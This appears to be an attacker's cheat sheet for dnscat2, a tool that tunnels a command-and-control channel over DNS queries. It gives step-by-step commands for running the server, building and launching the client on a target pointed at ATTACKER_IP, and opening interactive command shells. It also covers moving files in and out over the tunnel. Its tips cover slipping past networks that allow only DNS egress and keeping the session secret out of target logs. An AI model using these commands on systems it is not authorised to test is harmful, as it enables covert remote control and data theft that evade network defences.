# Introduction

+ dnscat2 tunnels traffic (and gives a full C2 channel with file transfer and command shells) over DNS queries — ideal when only DNS egress (UDP/53) is allowed.
+ Ruby-based server (`dnscat2.rb`) presents an interactive `dnscat>` console; a small `dnscat` client runs on the target.
+ Encrypted by default, supports shared-secret auth, multiple simultaneous sessions, and "shell"/"exec" drivers.

# Commands

1. **Start the server listening directly (no domain needed):**
```bash
$ ruby dnscat2.rb --dns server=0.0.0.0,port=53 --no-cache
```
+ Prints the ready-made client invocation including the session secret.

2. **Start the server with a proper delegated domain (recommended):**
```bash
$ ruby dnscat2.rb tunnel.example.com --dns server=0.0.0.0,port=53 --no-cache
```
+ Delegate `tunnel.example.com` NS records to your host in your DNS control panel.

3. **On the target, run the client:**
```bash
$ git clone https://github.com/iagox86/dnscat2.git && cd dnscat2/dnscat2/ && make
$ ./dnscat --dns server=ATTACKER_IP --secret=<from server banner>
```

4. **On the server, interact with the session:**
```bash
dnscat2> windows
dnscat2> session -i 1
```
+ `windows` lists sessions; `session -i N` attaches to one.

5. **Spawn a shell session and interact with it:**
```bash
dnscat> shell
```
+ `session -i <newid>` gives an interactive command shell; `download`/`upload` move files, too.

## Options

+ `--dns server=IP,port=53` — server binds here; client points here.
+ `--no-cache` — disable response caching (avoids stale tunnels behind caching resolvers).
+ `--secret=...` — shared-secret authentication printed by the server.
+ `--security=open|closed|locked` — session-establishment policy; `--delay`/`--max-packet-size` tune throughput.

## Notes

+ Kali: `apt install dnscat2-server` (or install Ruby gems — openssl, trollop — and run the .rb from source); Arch: no package — run from source.
+ As long as DNS queries are allowed you can tunnel reliably, but throughput is low (tens of KB/s) — use for shells/light transfer, not RDP.
+ Prefer a delegated subdomain — many networks drop forged A/TXT responses aimed straight at an IP.
+ Client supports Windows (.exe) and Linux; sessions are encrypted — keep the printed secret out of target logs.
